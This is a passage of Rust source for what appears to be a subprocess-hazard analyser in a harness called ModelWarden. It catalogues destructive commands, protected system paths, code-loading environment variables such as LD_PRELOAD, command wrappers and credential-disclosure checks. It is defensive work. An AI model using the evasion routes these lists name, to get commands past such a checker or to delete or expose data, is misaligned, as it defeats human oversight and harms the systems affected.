    }
}

/// Literal shell text: its commands, and Incomplete for structure this
/// analysis does not read (U25-R5, Reviewer F3).
fn assess_shell_text(text: &str, unread: bool, depth: usize) -> SubprocessAssessment {
    let (commands, heredoc) = shell_text_before_heredoc_body(text);
    let assessment = assess_command_words(&split_shell_words(commands), true, unread, depth);
    if heredoc || shell_text_has_unread_structure(commands) {
        combine_subprocess_assessments(SubprocessAssessment::Incomplete, assessment)
    } else {
        assessment
    }
}

/// The shell text up to the end of the line that opens a heredoc (`<<`), and
/// whether one opens. The body is data for its command, not commands, so it
/// is not read: read line by line, an inert body could look like a delete
/// and a delimiter trick could hide one (review #13595). A `<<<` here-string is
/// one word.
fn shell_text_before_heredoc_body(text: &str) -> (&str, bool) {
    let mut quote = None;
    let mut escaped = false;
    let mut chars = text.char_indices().peekable();
    while let Some((index, character)) = chars.next() {
        if escaped {
            escaped = false;
        } else if quote == Some('\'') {
            if character == '\'' {
                quote = None;
            }
        } else if character == '\\' {
            escaped = true;
        } else if quote == Some('"') {
            if character == '"' {
                quote = None;
            }
        } else if matches!(character, '\'' | '"') {
            quote = Some(character);
        } else if character == '<' && chars.next_if(|&(_, next)| next == '<').is_some() {
            if chars.next_if(|&(_, next)| next == '<').is_some() {
                continue;
            }
            let end = text[index..]
                .find('\n')
                .map_or(text.len(), |offset| index + offset);
            return (&text[..end], true);
        }
    }
    (text, false)
}

/// A subshell, group or process substitution: an unquoted `(` that does not
/// open a `$(` substitution (those are Incomplete on their own).
fn shell_text_has_unread_structure(text: &str) -> bool {
    let mut quote = None;
    let mut escaped = false;
    let mut previous = ' ';
    for character in text.chars() {
        if escaped {
            escaped = false;
        } else if quote == Some('\'') {
            if character == '\'' {
                quote = None;
            }
        } else if character == '\\' {
            escaped = true;
        } else if quote == Some('"') {
            if character == '"' {
                quote = None;
            }
        } else if matches!(character, '\'' | '"') {
            quote = Some(character);
        } else if character == '(' && previous != '$' {
            return true;
        }
        previous = character;
    }
    false
}

/// A shell this analysis reads `-c` text for.
fn is_shell_name(name: &str) -> bool {
    matches!(
        name.strip_suffix(".exe").unwrap_or(name),
        "sh" | "bash" | "dash" | "zsh" | "ksh" | "ash" | "fish" | "csh" | "tcsh" | "mksh"
    )
}

/// A program that runs code this analysis does not read: an interpreter on a
/// script file, `-c`/`-e` text, a module, stdin or an interactive session; a
/// program that starts a shell on unread text (`su`, `sg`, `script`,
/// `runuser`, `wsl`, Windows `cmd`); or a script run by its own name
/// (U25-R5, Reviewer F5, Reviewer G1/G3).
fn is_code_interpreter(name: &str) -> bool {
    let name = name.strip_suffix(".exe").unwrap_or(name);
    ["python", "pypy", "perl", "php", "ruby", "lua"]
        .iter()
        .any(|prefix| name.starts_with(prefix))
        || is_script_file(name)
        || matches!(
            name,
            "node"
                | "nodejs"
                | "deno"
                | "bun"
                | "irb"
                | "rscript"
                | "tclsh"
                | "osascript"
                | "pwsh"
                | "powershell"
                | "cmd"
                | "cscript"
                | "wscript"
                | "java"
                | "jshell"
                | "su"
                | "sg"
                | "script"
                | "runuser"
                | "wsl"
        )
}

/// A script file named as the program.
fn is_script_file(name: &str) -> bool {
    name.rsplit_once('.').is_some_and(|(stem, extension)| {
        !stem.is_empty()
            && matches!(
                extension,
                "sh" | "bash"
                    | "zsh"
                    | "py"
                    | "pyw"
                    | "pl"
                    | "rb"
                    | "js"
                    | "mjs"
                    | "cjs"
                    | "ts"
                    | "php"
                    | "lua"
                    | "ps1"
                    | "bat"
                    | "cmd"
                    | "vbs"
                    | "tcl"
                    | "awk"
            )
    })
}

/// The awk family: its program can call `system()`.
fn is_awk(name: &str) -> bool {
    matches!(
        name.strip_suffix(".exe").unwrap_or(name),
        "awk" | "gawk" | "mawk" | "nawk"
    )
}

/// A program that runs the command in its operands (U25-R5, Reviewer G3).
fn is_command_wrapper(name: &str) -> bool {
    matches!(
        name.strip_suffix(".exe").unwrap_or(name),
        "nice"
            | "timeout"
            | "nohup"
            | "setsid"
            | "stdbuf"
            | "ionice"
            | "chrt"
            | "taskset"
            | "time"
            | "command"
            | "exec"
            | "xargs"
            | "flock"
            | "watch"
            | "unbuffer"
            | "busybox"
            | "toybox"
            | "systemd-run"
            | "strace"
            | "ltrace"
            | "valgrind"
            | "chroot"
            | "unshare"
            | "nsenter"
            | "pkexec"
            | "firejail"
            | "bwrap"
            | "fakeroot"
            | "faketime"
            | "proot"
            | "torsocks"
            | "proxychains"
            | "proxychains4"
            | "parallel"
    )
}

/// A program the wrapper rule reads from: one that runs code or deletes, or
/// another wrapper.
fn runs_code_or_deletes(name: &str) -> bool {
    is_shell_name(name)
        || is_code_interpreter(name)
        || is_awk(name)
        || is_sed(name)
        || is_destructive_command(name)
        || is_command_wrapper(name)
        || matches!(name, "sudo" | "doas" | "env" | "find")
}

/// sed: its `e` command and `s///e` flag run shell commands.
fn is_sed(name: &str) -> bool {
    matches!(name.strip_suffix(".exe").unwrap_or(name), "sed" | "gsed")
}

/// An environment variable that makes programs load or run other code, or
/// tamper with ModelWarden's harness controls (`review #13605 M1`, `H699-04`).
fn is_code_loading_assignment(word: &str) -> bool {
    let Some((name, _)) = word.split_once('=') else {
        return false;
    };
    is_code_loading_env_name(name)
}

fn is_code_loading_env_name(name: &str) -> bool {
    name.starts_with("DYLD_")
        || name.starts_with("GIT_CONFIG_")
        || name.starts_with("MODELWARDEN_")
        || name.starts_with("CLAUDE_PLUGIN_OPTION_")
        || matches!(
            name,
            "LD_PRELOAD"
                | "LD_AUDIT"
                | "LD_LIBRARY_PATH"
                | "PATH"
                | "BASH_ENV"
                | "ENV"
                | "PYTHONPATH"
                | "PYTHONSTARTUP"
                | "PYTHONHOME"
                | "NODE_OPTIONS"
                | "NODE_PATH"
                | "PERL5OPT"
                | "PERL5LIB"
                | "PERL5DB"
                | "RUBYOPT"
                | "RUBYLIB"
                | "LUA_INIT"
                | "JAVA_TOOL_OPTIONS"
                | "_JAVA_OPTIONS"
                | "GIT_SSH"
                | "GIT_SSH_COMMAND"
                | "GIT_EXEC_PATH"
                | "GIT_EXTERNAL_DIFF"
                | "GIT_PAGER"
                | "GIT_EDITOR"
                | "GIT_ASKPASS"
                | "SSH_ASKPASS"
                | "SUDO_ASKPASS"
                | "PAGER"
                | "EDITOR"
                | "VISUAL"
                | "BROWSER"
                | "PROMPT_COMMAND"
                | "IFS"
                | "GCONV_PATH"
                | "OPENCODE_PURE"
                | "PI_CODING_AGENT_DIR"
                | "HERMES_HOME"
                | "HERMES_SESSION_ID"
                | "VIBE_APP_SERVER_CMD"
                | "VIBE_APP_SERVER_BIN"
        )
}

/// `find` (review #13605 M2). `-exec`/`-execdir`/`-ok`/`-okdir` run a command
/// on each path found, read here with `{}` as each start path; `-delete`
/// deletes under the start paths; an unread operand may be either.
fn assess_find(
    operands: &[String],
    shell_context: bool,
    unresolved_argument: bool,
    depth: usize,
) -> SubprocessAssessment {
    if operands.iter().any(|word| {
        word.contains("$(")
            || word.contains('`')
            || (shell_context && trim_command_punctuation(word).starts_with('$'))
    }) {
        return SubprocessAssessment::Incomplete;
    }
    let bare = |word: &str| word.trim_matches(['\'', '"']).to_owned();
    let mut index = 0;
    while let Some(word) = operands.get(index) {
        let value = bare(word);
        if matches!(value.as_str(), "-H" | "-L" | "-P") || value.starts_with("-O") {
            index += 1;
        } else if value == "-D" {
            index += 2;
        } else {
            break;
        }
    }
    let start = index.min(operands.len());
    let mut end = start;
    while operands
        .get(end)
        .is_some_and(|word| !bare(word).starts_with(['-', '(', '!', ',', '\\']))
    {
        end += 1;
    }
    if end - start > 8 {
        // More start paths than are read one by one (review #13615 R1).
        return SubprocessAssessment::Incomplete;
    }
    let roots: Vec<String> = if end == start {
        vec![".".to_owned()]
    } else {
        operands[start..end].to_vec()
    };
    let mut overall = SubprocessAssessment::Clear;
    let mut position = end;
    while position < operands.len() {
        let value = bare(&operands[position]);
        if matches!(value.as_str(), "-exec" | "-execdir" | "-ok" | "-okdir") {
            let command_end = operands[position + 1..]
                .iter()
                .position(|word| matches!(bare(word).as_str(), ";" | "\\;" | "+"))
                .map_or(operands.len(), |offset| position + 1 + offset);
            let command = &operands[position + 1..command_end];
            let assessment = if command.is_empty() || bare(&command[0]) == "{}" {
                // No command, or the found file itself is run.
                SubprocessAssessment::Incomplete
            } else {
                roots
                    .iter()
                    .fold(SubprocessAssessment::Clear, |found, root| {
                        let words: Vec<String> = command
                            .iter()
                            .map(|word| {
                                if bare(word) == "{}" {
                                    root.clone()
                                } else {
                                    word.clone()
                                }
                            })
                            .collect();
                        combine_subprocess_assessments(
                            found,
                            assess_one_command(
                                &words,
                                shell_context,
                                unresolved_argument,
                                depth + 1,
                            ),
                        )
                    })
            };
            overall = combine_subprocess_assessments(overall, assessment);
            position = command_end + 1;
        } else {
            if value == "-delete"
                && roots
                    .iter()
                    .any(|root| command_word_has_protected_path(root))
            {
                overall = combine_subprocess_assessments(overall, SubprocessAssessment::Hazard);
            }
            position += 1;
        }
    }
    overall
}

/// A wrapper that starts a shell when no command follows its operands:
/// `chroot` after its directory, the others after their options.
fn starts_shell_without_command(wrapper: &str, operands: &[String]) -> bool {
    let needed = match wrapper {
        "chroot" => 2,
        "unshare" | "nsenter" | "firejail" | "fakeroot" | "proot" => 1,
        _ => return false,
    };
    operands
        .iter()
        .filter(|word| {
            let value = trim_command_punctuation(word);
            !value.starts_with('-') && !value.starts_with(|c: char| c.is_ascii_digit())
        })
        .count()
        < needed
}

/// An operand a shell would read as more than one word or as syntax.
fn looks_like_shell_text(word: &str) -> bool {
    word.chars().any(|character| {
        character.is_whitespace()
            || matches!(
                character,
                ';' | '|' | '&' | '$' | '`' | '<' | '>' | '(' | ')' | '{' | '}'
            )
    })
}

/// `NAME=value` before a shell command.
fn is_shell_assignment(word: &str) -> bool {
    word.split_once('=').is_some_and(|(name, _)| {
        name.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_')
            && name
                .chars()
                .all(|character| character.is_ascii_alphanumeric() || character == '_')
    })
}

/// A redirection before a shell command (`>log`, `2> log`, `<<<text`): the
/// words it takes, its operator alone taking the next word as its target.
fn leading_redirection_words(word: &str) -> Option<usize> {
    let operator = word.trim_start_matches(|c: char| c.is_ascii_digit());
    if !operator.starts_with(['<', '>']) {
        return None;
    }
    let target = operator.trim_start_matches(['<', '>', '&', '|']);
    Some(if target.is_empty() { 2 } else { 1 })
}

/// A command word a shell runs as written: a name or a path (`~` expands
/// to a home folder), or `[`, `[[` or `:`.
fn is_plain_command_word(word: &str) -> bool {
    matches!(word, "[" | "[[" | ":")
        || (!word.is_empty()
            && word.chars().all(|character| {
                character.is_ascii_alphanumeric()
                    || matches!(
                        character,
                        '.' | '_' | '-' | '+' | '/' | '\\' | ':' | '@' | '%' | '~'
                    )
            }))
}

/// Whether `shell=` starts a shell (U25-R5): a literal `True` or `1` does; a
/// literal `False`, `0` or `None`, or no keyword, does not; anything else is
/// unknown.
#[derive(Clone, Copy, PartialEq, Eq)]
enum ShellMode {
    Off,
    On,
    Unknown,
}

fn shell_mode(call: &CallSite, tokens: &[Token]) -> ShellMode {
    let mut mode = ShellMode::Off;
    for arg in &call.args {
        if let Some(value) = keyword_argument_value(tokens, arg.clone(), "shell") {
            let value = trim_newlines(tokens, value);
            let single = (value.end == value.start + 1).then(|| tokens[value.start].text.as_str());
            mode = match single {
                Some("True" | "1") => ShellMode::On,
                Some("False" | "0" | "None") => ShellMode::Off,
                _ => ShellMode::Unknown,
            };
        }
    }
    mode
}

/// The `executable=` keyword of a process call (U25-R5).
enum ExecutableKeyword {
    Absent,
    Literal(String),
    Unread,
}

fn executable_keyword(call: &CallSite, tokens: &[Token]) -> ExecutableKeyword {
    let mut found = ExecutableKeyword::Absent;
    for arg in &call.args {
        if let Some(value) = keyword_argument_value(tokens, arg.clone(), "executable") {
            let value = trim_newlines(tokens, value);
            let indices: Vec<usize> = value
                .clone()
                .filter(|&index| tokens[index].kind != TokenKind::Newline)
                .collect();
            found = if is_none_literal(tokens, value) {
                ExecutableKeyword::Absent
            } else {
                literal_string_element(tokens, &indices)
                    .map_or(ExecutableKeyword::Unread, ExecutableKeyword::Literal)
            };
        }
    }
    found
}

/// A `*`/`**` argument, or a positional argument after `bufsize` (Popen's
/// third is `executable`, its ninth `shell`): either may set what runs.
fn call_has_unread_options(call: &CallSite, tokens: &[Token]) -> bool {
    call.args.iter().enumerate().skip(1).any(|(position, arg)| {
        let arg = trim_newlines(tokens, arg.clone());
        arg.start < arg.end
            && (matches!(tokens[arg.start].text.as_str(), "*" | "**")
                || (position >= 2 && !is_keyword_argument(arg, tokens)))
    })
}

fn is_string_prefix(value: &str) -> bool {
    matches!(
        value.to_ascii_lowercase().as_str(),
        "r" | "b" | "u" | "f" | "br" | "rb" | "fr" | "rf"
    )
}

fn split_shell_words(text: &str) -> Vec<String> {
    let mut words = Vec::new();
    let mut current = String::new();
    let mut quote = None;
    let mut escaped = false;
    let mut chars = text.chars().peekable();
    while let Some(character) = chars.next() {
        if escaped {
            current.push(character);
            escaped = false;
            continue;
        }
        if character == '\\' {
            // R22-Y-01: Single quotes preserve backslashes literally in POSIX
            // shells; outside single quotes strip the escaping backslash so
            // `r\m` normalizes to `rm` and `\"` inside double quotes unescapes.
            if quote == Some('\'') {
                current.push(character);
                continue;
            }
            if chars.next_if_eq(&'\n').is_some() {
                // U25-R5 (review #13595): a line continuation joins the lines;
                // it does not end a command.
                continue;
            }
            if quote == Some('"') {
                if let Some(&next) = chars.peek()
                    && matches!(next, '$' | '`' | '"' | '\\')
                {
                    current.push(chars.next().unwrap_or(next));
                } else {
                    current.push(character);
                }
                continue;
            }
            escaped = true;
            continue;
        }
        if let Some(active_quote) = quote {
            current.push(character);
            if character == active_quote {
                quote = None;
            }
            continue;
        }
        if matches!(character, '\'' | '"') {
            current.push(character);
            quote = Some(character);
            continue;
        }
        if character == '\n' {
            // U25-R5 (Reviewer F3): an unquoted newline ends a command, like `;`.
            push_nonempty_word(&mut words, &mut current);
            words.push(";".to_owned());
            continue;
        }
        if character.is_whitespace() {
            push_nonempty_word(&mut words, &mut current);
            continue;
        }
        if character == '&'
            && (current.ends_with(['<', '>']) || (current.is_empty() && chars.peek() == Some(&'>')))
        {
            // U25-R5: `2>&1`, `>&2`, `&>log` are redirections, not command
            // separators.
            current.push(character);
            continue;
        }
        if matches!(character, ';' | '|' | '&') {
            push_nonempty_word(&mut words, &mut current);
            let mut separator = character.to_string();
            if chars.peek() == Some(&character) {
                separator.push(chars.next().unwrap_or(character));
            }
            words.push(separator);
            continue;
        }
        current.push(character);
    }
    push_nonempty_word(&mut words, &mut current);
    words
}

fn push_nonempty_word(words: &mut Vec<String>, current: &mut String) {
    if !current.is_empty() {
        words.push(std::mem::take(current));
    }
}

fn assess_command_words(
    words: &[String],
    shell_context: bool,
    unresolved_argument: bool,
    depth: usize,
) -> SubprocessAssessment {
    if depth > 8 || words.len() > 128 {
        return SubprocessAssessment::Incomplete;
    }
    if shell_context {
        let mut overall = SubprocessAssessment::Clear;
        let mut segment = Vec::new();
        for word in words {
            if matches!(word.as_str(), ";" | "|" | "||" | "&" | "&&") {
                overall = combine_subprocess_assessments(
                    overall,
                    assess_one_command(&segment, true, unresolved_argument, depth),
                );
                segment.clear();
            } else {
                segment.push(word.clone());
            }
        }
        overall = combine_subprocess_assessments(
            overall,
            assess_one_command(&segment, true, unresolved_argument, depth),
        );
        overall
    } else {
        assess_one_command(words, false, unresolved_argument, depth)
    }
}

fn combine_subprocess_assessments(
    left: SubprocessAssessment,
    right: SubprocessAssessment,
) -> SubprocessAssessment {
    match (left, right) {
        (SubprocessAssessment::Hazard, _) | (_, SubprocessAssessment::Hazard) => {
            SubprocessAssessment::Hazard
        }
        (SubprocessAssessment::Incomplete, _) | (_, SubprocessAssessment::Incomplete) => {
            SubprocessAssessment::Incomplete
        }
        _ => SubprocessAssessment::Clear,
    }
}

fn assess_one_command(
    words: &[String],
    shell_context: bool,
    unresolved_argument: bool,
    depth: usize,
) -> SubprocessAssessment {
    if words.is_empty() {
        return SubprocessAssessment::Clear;
    }
    if depth > 8 {
        return SubprocessAssessment::Incomplete;
    }
    let executable = normalized_command_word(&words[0]);
    if executable.contains("$(") || executable.contains('`') || executable.starts_with('$') {
        return SubprocessAssessment::Incomplete;
    }
    let raw = trim_command_punctuation(&words[0]);
    if is_shell_assignment(raw) {
        // U25-R5: `NAME=value` before a command (in shell text, or after
        // `sudo`) sets its environment. A value that runs a command is
        // unread, and a name that makes programs load other code leaves the
        // command unseen (review #13605 M1).
        if words[0].contains("$(") || words[0].contains('`') {
            return SubprocessAssessment::Incomplete;
        }
        let rest = assess_one_command(&words[1..], shell_context, unresolved_argument, depth + 1);
        return if is_code_loading_assignment(raw) {
            combine_subprocess_assessments(SubprocessAssessment::Incomplete, rest)
        } else {
            rest
        };
    }
    if shell_context {
        // U25-R5 (Reviewer F3): the command a shell runs follows any leading
        // redirections and the words that open a compound command. A command
        // word that is not a plain name (a group, a glob, a quoted or
        // brace-built word), or a construct that runs further text (`eval`,
        // `source`, `trap`, a loop, a function), is not read.
        if let Some(skip) = leading_redirection_words(raw) {
            if words[0].contains("$(") || words[0].contains('`') {
                return SubprocessAssessment::Incomplete;
            }
            return assess_one_command(
                &words[skip.min(words.len())..],
                true,
                unresolved_argument,
                depth + 1,
            );
        }
        if matches!(
            executable.as_str(),
            "!" | "if" | "then" | "else" | "elif" | "do" | "while" | "until"
        ) {
            return assess_one_command(&words[1..], true, unresolved_argument, depth + 1);
        }
        if matches!(
            executable.as_str(),
            "for"
                | "case"
                | "select"
                | "function"
                | "coproc"
                | "eval"
                | "source"
                | "."
                | "trap"
                // Later commands run something else: an alias (dash expands
                // them), a hashed path, a builtin loaded from a library
                // (review #13615 R2).
                | "alias"
                | "hash"
                | "enable"
        ) || !is_plain_command_word(raw)
        {
            return SubprocessAssessment::Incomplete;
        }
        // `export PATH=…` changes what later commands load (review #13605 M1).
        if matches!(
            executable.as_str(),
            "export" | "declare" | "typeset" | "readonly" | "local"
        ) && words[1..]
            .iter()
            .any(|word| is_code_loading_assignment(trim_command_punctuation(word)))
        {
            return SubprocessAssessment::Incomplete;
        }
    }
    if matches!(executable.as_str(), "sudo" | "doas" | "env") {
        let mut index = 1;
        let mut loads_code = false;
        if matches!(executable.as_str(), "sudo" | "doas") {
            while index < words.len() {
                let option = normalized_command_word(&words[index]);
                if option == "--" {
                    index += 1;
                    break;
                }
                if !option.starts_with('-') {
                    break;
                }
                if matches!(
                    option.as_str(),
                    "-u" | "-g"
                        | "-h"
                        | "-p"
                        | "-C"
                        | "-T"
                        | "--user"
                        | "--group"
                        | "--host"
                        | "--prompt"
                        | "--chdir"
                        | "--command-timeout"
                ) {
                    index += 2;
                } else {
                    index += 1;
                }
            }
        } else {
            while index < words.len() {
                let option = normalized_command_word(&words[index]);
                if option == "--" {
                    index += 1;
                    break;
                }
                if option == "-i" || option == "--ignore-environment" || option == "-0" {
                    index += 1;
                } else if matches!(option.as_str(), "-u" | "--unset" | "-C" | "--chdir") {
                    index += 2;
                } else if option.starts_with("--unset=") || option.starts_with("--chdir=") {
                    index += 1;
                } else if option == "-S" || option == "--split-string" {
                    return SubprocessAssessment::Incomplete;
                } else if !option.starts_with('-') && option.contains('=') {
                    loads_code |=
                        is_code_loading_assignment(trim_command_punctuation(&words[index]));
                    index += 1;
                } else {
                    break;
                }
            }
        }
        if index >= words.len() {
            return SubprocessAssessment::Incomplete;
        }
        let rest = assess_command_words(
            &words[index..],
            shell_context,
            unresolved_argument,
            depth + 1,
        );
        return if loads_code {
            combine_subprocess_assessments(SubprocessAssessment::Incomplete, rest)
        } else {
            rest
        };
    }

    if executable == "command"
        && words
            .get(1)
            .is_some_and(|word| matches!(trim_command_punctuation(word), "-v" | "-V"))
        && words[2..]
            .iter()
            .all(|word| !word.contains("$(") && !word.contains('`'))
    {
        // U25-R5 (review #13548): `command -v x` looks a program up; it runs
        // nothing, like `type x` and `which x`.
        return SubprocessAssessment::Clear;
    }

    if is_command_wrapper(&executable) {
        // U25-R5: the wrapped program is the first operand that is neither an
        // option nor a number (`timeout 5`, `nice -n 5`, `taskset 0x3`).
        // Read from it when it runs code, deletes, wraps again or is unread
        // or a shell expansion. As option arity is not known, an unread
        // operand elsewhere may be the program behind an option value
        // (`timeout -s KILL 5 x`), so it is Incomplete (Reviewer F4). Otherwise
        // read from any later literal operand that runs code (a lock file or
        // option value came first, as in `flock /var/lock/x python3 y.py`).
        let operands = &words[1..];
        let opaque = |word: &str| {
            word == UNKNOWN_WORD
                || (shell_context
                    && (word.starts_with('$') || word.contains("$(") || word.contains('`')))
        };
        let has_option = |names: &[&str]| {
            operands.iter().any(|word| {
                let value = trim_command_punctuation(word);
                names.iter().any(|name| {
                    value
                        .strip_prefix(name)
                        .is_some_and(|rest| rest.is_empty() || rest.starts_with('='))
                })
            })
        };
        // Wrappers that hand their operands to a shell as text (Reviewer G3,
        // Reviewer F4): `parallel`, `flock -c`, and `watch` without `-x`.
        if executable == "parallel"
            || (executable == "flock" && has_option(&["-c", "--command"]))
            || (executable == "watch"
                && !has_option(&["-x", "--exec"])
                && operands.iter().any(|word| looks_like_shell_text(word)))
        {
            return SubprocessAssessment::Incomplete;
        }
        let program = operands.iter().position(|word| {
            let value = trim_command_punctuation(word);
            !value.starts_with('-') && !value.starts_with(|c: char| c.is_ascii_digit())
        });
        let from = match program {
            Some(offset)
                if opaque(&operands[offset])
                    || runs_code_or_deletes(&normalized_command_word(&operands[offset])) =>
            {
                Some(offset)
            }
            _ if operands.iter().any(|word| opaque(word)) => {
                return SubprocessAssessment::Incomplete;
            }
            _ => operands
                .iter()
                .position(|word| runs_code_or_deletes(&normalized_command_word(word))),
        };
        return match from {
            Some(offset) => assess_command_words(
                &operands[offset..],
                shell_context,
                unresolved_argument,
                depth + 1,
            ),
            // `chroot dir`, `unshare`, `fakeroot`, …: no command, so a shell
            // on stdin or a session.
            None if starts_shell_without_command(&executable, operands) => {
                SubprocessAssessment::Incomplete
            }
            None => SubprocessAssessment::Clear,
        };
    }

    if is_awk(&executable)
        && words[1..].iter().any(|word| {
            // U25-R5 (Reviewer G4, Reviewer F5): an awk program can call `system()`.
            // One read from a file or from an unread operand is not read; a
            // literal inline program stays Clear (residual R6b).
            let value = trim_command_punctuation(word);
            word.contains("$(")
                || word.contains('`')
                || (shell_context && value.starts_with('$'))
                || ["-f", "-E", "-i", "--file", "--exec", "--include"]
                    .iter()
                    .any(|option| value.starts_with(option))
        })
    {
        return SubprocessAssessment::Incomplete;
    }

    if is_sed(&executable)
        && words[1..].iter().any(|word| {
            // U25-R5 (review #13605 S1): sed's `e` command and `s///e` flag run
            // shell commands. A script read from a file or from an unread
            // operand is not read; a literal script stays Clear (residual
            // R6b).
            let value = trim_command_punctuation(word);
            word.contains("$(")
                || word.contains('`')
                || (shell_context && value.starts_with('$'))
                || value.starts_with("--file")
                || (value.starts_with('-')
                    && !value.starts_with("--")
                    && value[1..]
                        .chars()
                        .take_while(char::is_ascii_alphabetic)
                        .any(|option| option == 'f'))
        })
    {
        return SubprocessAssessment::Incomplete;
    }

    if executable
        .strip_suffix(".exe")
        .unwrap_or(executable.as_str())
        == "find"
    {
        return assess_find(&words[1..], shell_context, unresolved_argument, depth);
    }

    if is_code_interpreter(&executable) {
        // U25-R5: only a version or help query is proved not to run code.
        // Case matters: `python -V` is the version, `python -v` a verbose
        // interactive session.
        let query = words.len() > 1
            && words[1..].iter().all(|word| {
                matches!(
                    trim_command_punctuation(word),
                    "--version" | "-V" | "--help" | "-h"
                )
            });
        return if query {
            SubprocessAssessment::Clear
        } else {
            SubprocessAssessment::Incomplete
        };
    }

    if is_shell_name(&executable) {
        let mut command_index = None;
        let mut index = 1;
        while index < words.len() {
            let option = normalized_command_word(&words[index]);
            if option == "--" {
                break;
            }
            if option == "-c" || (option.starts_with('-') && option[1..].contains('c')) {
                command_index = Some(index + 1);
                break;
            }
            if option.starts_with('-') {
                index += 1;
            } else {
                break;
            }
        }
        let Some(command_index) = command_index else {
            return SubprocessAssessment::Incomplete;
        };
        let Some(command_text) = words.get(command_index) else {
            return SubprocessAssessment::Incomplete;
        };
        let result = assess_shell_text(command_text, false, depth + 1);
        if result != SubprocessAssessment::Clear {
            return result;
        }
        if command_text.contains("$(") || command_text.contains('`') {
            return SubprocessAssessment::Incomplete;
        }
        return SubprocessAssessment::Clear;
    }

    if is_destructive_command(&executable) {
        if words[1..]
            .iter()
            .any(|word| command_word_has_protected_path(word))
        {
            return SubprocessAssessment::Hazard;
        }
        let has_unresolved_path = unresolved_argument
            || words[1..].iter().any(|word| {
                let value = trim_command_punctuation(word);
                value.starts_with('$')
                    || value.contains("$(")
                    || value.contains('`')
                    || value.starts_with('~')
                    || (!value.starts_with('-') && !value.starts_with('/') && value.contains('*'))
            });
        if has_unresolved_path || words.len() == 1 {
            return SubprocessAssessment::Incomplete;
        }
    }
    if shell_context
        && words
            .iter()
            .any(|word| word.contains("$(") || word.contains('`'))
    {
        return SubprocessAssessment::Incomplete;
    }
    SubprocessAssessment::Clear
}

fn normalized_command_word(word: &str) -> String {
    trim_command_punctuation(word)
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(word)
        .to_ascii_lowercase()
}

fn trim_command_punctuation(word: &str) -> &str {
    word.trim_matches(|character: char| {
        matches!(character, '\'' | '"' | ';' | '|' | '&' | '(' | ')' | ',')
    })
}

fn is_destructive_command(command: &str) -> bool {
    matches!(
        command,
        "rm" | "rmdir" | "shred" | "wipe" | "del" | "erase" | "remove-item" | "format"
    )
}

fn command_word_has_protected_path(word: &str) -> bool {
    let path = trim_command_punctuation(word);
    if is_protected_path(path) {
        return true;
    }
    let unresolved = path
        .find(['$', '`', '*', '?'])
        .map(|index| &path[..index])
        .unwrap_or(path);
    is_protected_path(unresolved)
}

fn is_protected_path(path: &str) -> bool {
    let normalized = path
        .trim_matches(|ch| matches!(ch, '"' | '\'' | ' '))
        .to_ascii_lowercase()
        .replace('\\', "/");
    [
        "/",
        "/etc",
        "/root",
        "/home",
        "/usr",
        "/bin",
        "/sbin",
        "/boot",
        "/proc",
        "/sys",
        "/var/lib",
        "c:/windows",
        "~",
    ]
    .iter()
    .any(|prefix| normalized == *prefix || normalized.starts_with(&format!("{prefix}/")))
}

fn is_data_derived_traversal(
    tokens: &[Token],
    range: Range<usize>,
    constants: &ConstantMap,
    mutation: bool,
) -> bool {
    let Some(expression) = tokens.get(range.clone()) else {
        return false;
    };
    for token in expression {
        if token.kind == TokenKind::String {
            let value = decode_simple_escapes(&token.text).replace('\\', "/");
            if value.split('/').any(|segment| segment == "..") {
                return true;
            }
        }
        if token.kind == TokenKind::Identifier
            && matches!(
                token.text.as_str(),
                "request"
                    | "query"
                    | "argv"
                    | "user_path"
                    | "user_input"
                    | "uploaded_path"
                    | "path_param"
                    | "filename_from_request"
                    | "input"
            )
        {
            return true;
        }
    }
    let resolved_vals = constant_strings(tokens, range.clone(), constants);
    if resolved_vals.iter().any(|val| {
        val.replace('\\', "/")
            .split('/')
            .any(|segment| segment == "..")
    }) {
        return true;
    }
    let resolved_none = resolved_vals.is_empty();
    if resolved_none && expression.iter().any(|token| token.text == "[") {
        return true;
    }
    if resolved_none
        && expression.iter().any(|token| token.text == "/")
        && expression.iter().any(|token| {
            token.kind == TokenKind::Identifier
                && !matches!(token.text.as_str(), "Path" | "pathlib" | "PurePath")
                && !constants.contains_key(&token.text)
        })
    {
        return true;
    }
    if resolved_none
        && expression.iter().any(|token| {
            token.kind == TokenKind::Identifier
                && matches!(token.text.as_str(), "join" | "joinpath")
        })
    {
        return true;
    }
    if resolved_none
        && expression.windows(3).any(|window| {
            window[0].kind == TokenKind::Identifier
                && window[1].text == "."
                && window[2].kind == TokenKind::Identifier
                && !matches!(
                    window[0].text.as_str(),
                    "os" | "path" | "pathlib" | "Path" | "PurePath"
                )
        })
    {
        return true;
    }
    mutation && resolved_none
}

fn is_disclosure_call(name: &str) -> bool {
    matches!(
        name,
        "print"
            | "sys.stdout.write"
            | "sys.stderr.write"
            | "logging.info"
            | "logging.warning"
            | "logging.error"
    )
}

fn credential_value_assignments(
    tokens: &[Token],
    calls: &[CallSite],
    credential_reads: &[&CallSite],
) -> HashSet<String> {
    let mut values = HashSet::new();
    for index in 0..tokens.len().saturating_sub(1) {
        if tokens[index].kind != TokenKind::Identifier || !token_is(tokens, index + 1, "=") {
            continue;
        }
        let end = line_end(tokens, index + 2);
        if calls.iter().any(|call| {
            credential_reads.iter().any(|read| {
                call.open <= read.open
                    && read.close <= call.close
                    && read.open >= index + 2
                    && read.close < end
            })
        }) || credential_reads
            .iter()
            .any(|read| read.open >= index + 2 && read.close < end)
        {
            values.insert(tokens[index].text.clone());
        }
    }
    values
}

fn call_contains_credential(
    call: &CallSite,
    tokens: &[Token],
    credential_reads: &[&CallSite],
    credential_values: &HashSet<String>,
) -> bool {
    call.args.iter().any(|arg| {
        credential_reads
            .iter()
            .any(|read| read.open >= arg.start && read.close < arg.end)
            || tokens[arg.clone()].iter().any(|token| {
                token.kind == TokenKind::Identifier && credential_values.contains(&token.text)
            })
    })
}

fn token_is(tokens: &[Token], index: usize, value: &str) -> bool {
    tokens.get(index).is_some_and(|token| token.text == value)
}

fn add_reason(reasons: &mut Vec<&'static str>, value: &'static str) {
    if !reasons.contains(&value) {
        reasons.push(value);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn no_process_accepts_text_edit_helpers_and_data_modules() {
        for source in [
            "import sys\np=sys.argv[1]\ns=open(p).read()\ns=s.replace('old', '`chmod u+s` and 4755')\nopen(p,'w').write(s)\nprint(s.count('chmod'))",
